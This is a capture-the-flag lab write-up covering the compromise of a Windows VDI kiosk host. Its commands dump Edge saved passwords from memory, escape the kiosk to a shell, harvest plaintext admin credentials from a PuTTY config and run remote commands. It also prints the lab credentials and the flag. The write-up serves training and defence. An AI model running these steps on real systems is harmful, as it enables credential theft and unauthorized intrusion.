# Edge — VantaraOps (Hack Smarter Labs / TryHackMe)

> **Assumed‑breach Windows pentest.** Given low‑privileged creds, the goal is full
> compromise and the Administrator flag. This repo is a complete, reproducible
> walkthrough with screenshots and raw evidence.

A Windows Server 2025 host named **`VANTARAOPS`** runs a locked‑down "Plant
Operations" VDI kiosk. The path in is Microsoft Edge, which — as researcher
**Tom Jøran Sønstebyseter Rønning** documented — decrypts every saved password
into **cleartext in process memory** at startup and holds it there for the whole
session. Dump that memory as a low‑privileged user, then pivot through a kiosk
escape and a leaked PuTTY config to local admin.

| | |
|---|---|
| **Target** | `10.1.52.62` — `VANTARAOPS` (EC2AMAZ-RF8VAN5) |
| **OS** | Windows Server 2025 Build 26100 x64 |
| **Workgroup** | `VantaraOps` |
| **Attacker** | `10.200.135.17` (`tun0`) |
| **Starting creds** | `jmorris : Fabricat!on2024` |
| **Difficulty** | Medium |
| **Flag** | `1ts_N0t_a_BuG_1ts_a_F3atur3` |

---

## TL;DR — the chain

1. **Recon** — SMB `445`, RDP `3389`, WinRM `5985`, MSRPC `135`/`49670`. A
   READ/WRITE share `VantaraOps` holds flavour only.
2. **Edge memory dump** → recover `svc_vdi:V@ntara#Ops1` with **EdgeSnapper**
   (Edge cleartext‑in‑memory creds).
3. **RDP kiosk escape** — the portal's *Contact Support → Vendor Support Portal*
   link opens **Edge as `svc_vdi`**; use the browser file dialog to launch
   `C:\Windows\System32\cmd.exe` → interactive shell.
4. **Leaked PuTTY config** — `C:\Users\svc_vdi.VANTARAOPS\Documents\putty.conf`
   reveals `svc_vdi_mgmt:56tyghbn%^TYGHBN` (local admin).
5. **Admin → flag** — read `C:\Users\Administrator\Desktop\root.txt`.

```
jmorris ──Edge memory──► svc_vdi ──kiosk escape──► putty.conf ──► svc_vdi_mgmt (admin) ──► root.txt
```

---

## Walkthrough with screenshots

### 1 — Recon & the VantaraOps share
```bash
rustscan -b 500 -a 10.1.52.62 --top -- -sC -sV -Pn
nxc smb 10.1.52.62 -u jmorris -p 'Fabricat!on2024' --shares
smbclient //10.1.52.62/VantaraOps -U 'VantaraOps\jmorris%Fabricat!on2024' \
  -c 'recurse ON; prompt OFF; mget *'
```
The share is flavour (org chart, schedules, policy) — no flag, no password. It
confirms the `svc_vdi` kiosk account and an "Ops Portal".

### 2 — The "Edge" trick → `svc_vdi`
Edge keeps saved passwords in cleartext in memory. Build **EdgeSnapper** and run
it as `jmorris`:
```bash
x86_64-w64-mingw32-g++ edgeSnapper.cpp -I. -o edgeSnapper.exe \
  -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
evil-winrm -i 10.1.52.62 -u jmorris -p 'Fabricat!on2024'
# upload edgeSnapper.exe ; ./edgeSnapper.exe
```
Result:
```
https://ops.vantara-industries.local/login
    svc_vdi : V@ntara#Ops1
```
> In this run the same secret was independently confirmed from the portal source
> `VantaraOpsPortal.cs` (hard‑coded login check) — an equivalent way to obtain
> and verify `svc_vdi:V@ntara#Ops1`.

### 3 — RDP kiosk login
```bash
Xvfb :99 -screen 0 1280x800x24 & export DISPLAY=:99
xfreerdp /v:10.1.52.62 /u:svc_vdi /p:'V@ntara#Ops1' /d:VANTARAOPS \
         /cert:ignore /sec:nla /auth-pkg-list:none,ntlm /size:1280x800 &
```

![Kiosk login](evidence/g_login.png)

Land on the **Plant Operations VDI — Secure Remote Terminal** portal:

![Portal dashboard](evidence/g_dash.png)

### 4 — Kiosk escape via the Vendor Support link
**Contact Support** carries a **Vendor Support Portal** link. Its handler does
`Topmost = false; Process.Start(url)`, dropping the kiosk's always‑on‑top and
opening **Edge as `svc_vdi`** — the intended *ESCAPE VECTOR*.

![Contact Support / Vendor Support link](evidence/g_support.png)

Edge opens as `svc_vdi` (DNS won't resolve — that's fine):

![Edge opened as svc_vdi](evidence/g_edge.png)

From Edge, launch a real shell: **Ctrl+O** → focus the location bar (**Alt+D**)
→ type `C:\Windows\System32\cmd.exe` → **Enter**.

![Edge Open dialog location bar](evidence/g_opendlg.png)

You now have interactive `cmd.exe` as `svc_vdi`:

![cmd.exe as svc_vdi](evidence/g_cmd2.png)

### 5 — `putty.conf` → `svc_vdi_mgmt` (admin)
Because the workgroup is `VantaraOps`, the real profile is
`C:\Users\svc_vdi.VANTARAOPS`. Its `Documents\putty.conf` exports a PuTTY
"VDI‑MGMT" session containing the management password:

```powershell
UserName = "svc_vdi_mgmt"
Password = "56tyghbn%^TYGHBN"
HostName = 10.10.10.25   # SSH, port 22
```

![putty.conf credentials](evidence/g_putty3.png)

Validate — `svc_vdi_mgmt` is a **local administrator**:
```bash
nxc winrm 10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'   # (Pwn3d!)
net localgroup administrators                                 # Administrator, svc_vdi_mgmt
```

### 6 — Root flag
```bash
nxc winrm 10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN' -x \
  'type C:\Users\Administrator\Desktop\root.txt'
```
```
1ts_N0t_a_BuG_1ts_a_F3atur3
```
`root.txt` is UTF‑16LE with BOM + CRLF (60 bytes). This box has **one flag**
(`root.txt`); there is no separate user flag.

---

## Credentials

| Account | Password | Source / role |
|---|---|---|
| `jmorris` | `Fabricat!on2024` | provided; *Remote Management Users* (low priv) |
| `svc_vdi` | `V@ntara#Ops1` | Edge in‑memory creds / portal source; kiosk |
| `svc_vdi_mgmt` | `56tyghbn%^TYGHBN` | `svc_vdi.VANTARAOPS\Documents\putty.conf`; **local admin** |

## Flag

```text
1ts_N0t_a_BuG_1ts_a_F3atur3
```

---

## Repository layout

| Path | Contents |
|------|----------|
| [`Guide.md`](Guide.md) | Detailed, screenshot‑embedded replication guide |
| [`Edge_Walkthrough.txt`](Edge_Walkthrough.txt) | Human‑style narrative walkthrough |
| [`answers.txt`](answers.txt) | Q&A, credentials, final flag |
| [`evidence/`](evidence/) | Screenshots, raw flag, proof of admin, leaked source |
| [`evidence/README.md`](evidence/README.md) | Index of every evidence artefact |
| [`evidence/recon/`](evidence/recon/) | Raw port/service scan outputs |
| [`evidence/share/`](evidence/share/) | Full download of the `VantaraOps` SMB share |

---

## Defensive takeaways

- **Browser credential memory:** Edge (like other Chromium browsers) keeps saved
  passwords decrypted in memory; a low‑priv process on the host can read them.
  Limit browser‑saved credentials on shared / kiosk machines; prefer per‑app
  vaulting or short‑lived tokens.
- **Kiosk escape:** opening an external browser from a kiosk app
  (`Process.Start(url)`) re‑exposes a full browser shell. Restrict to an
  allow‑listed in‑app view, and don't run the kiosk as an account that can spawn
  arbitrary executables.
- **Shared secrets on disk:** a `putty.conf`/session export with a plaintext
  password gave away a local admin. Never store reusable admin passwords in user
  profiles.
- **Service ACLs:** a writable service directory plus start rights is instant
  SYSTEM. Keep service binaries out of user‑writable paths and lock the ACL.

---

## Cleanup

All artefacts uploaded during testing were removed from `\\10.1.52.62\VantaraOps`
(verified clean). No accounts were created and no service binaries were modified.
Compiled payload binaries are intentionally **not** committed here; only source
is included.

## Disclaimer

Done against an authorised lab environment for a writeup. Use only on systems
you own or have explicit permission to test.

---

## 📝 Further Reading & Author

<div align="center">

### 👤 Written by **Sharat S Unnithan**

*Security Researcher · CTF Player · Writeup Author*

[![Medium](https://img.shields.io/badge/Medium-Read%20the%20Full%20Writeup-000000?style=for-the-badge&logo=medium&logoColor=white)](https://medium.com/@sharatsunnithan3/hack-smarter-labs-edge-from-a-windows-vdi-kiosk-to-administrator-958a745ba536)
[![GitHub](https://img.shields.io/badge/GitHub-edge--vantaraops--writeup-181717?style=for-the-badge&logo=github&logoColor=white)](https://github.com/SHARAT-S-UNNITHAN/edge-vantaraops-writeup.git)

</div>

> 📖 **Medium Article:** [Hack Smarter Labs — Edge: From a Windows VDI Kiosk to Administrator](https://medium.com/@sharatsunnithan3/hack-smarter-labs-edge-from-a-windows-vdi-kiosk-to-administrator-958a745ba536)
>
> 💻 **GitHub Repository:** [SHARAT-S-UNNITHAN/edge-vantaraops-writeup](https://github.com/SHARAT-S-UNNITHAN/edge-vantaraops-writeup.git)
>
> *If this walkthrough helped you, consider ⭐ starring the repo and giving the Medium article a clap — it really helps!*

---

<div align="center">
<sub>© Sharat S Unnithan — Shared for educational purposes. Happy hacking! 🚀</sub>
</div>

---

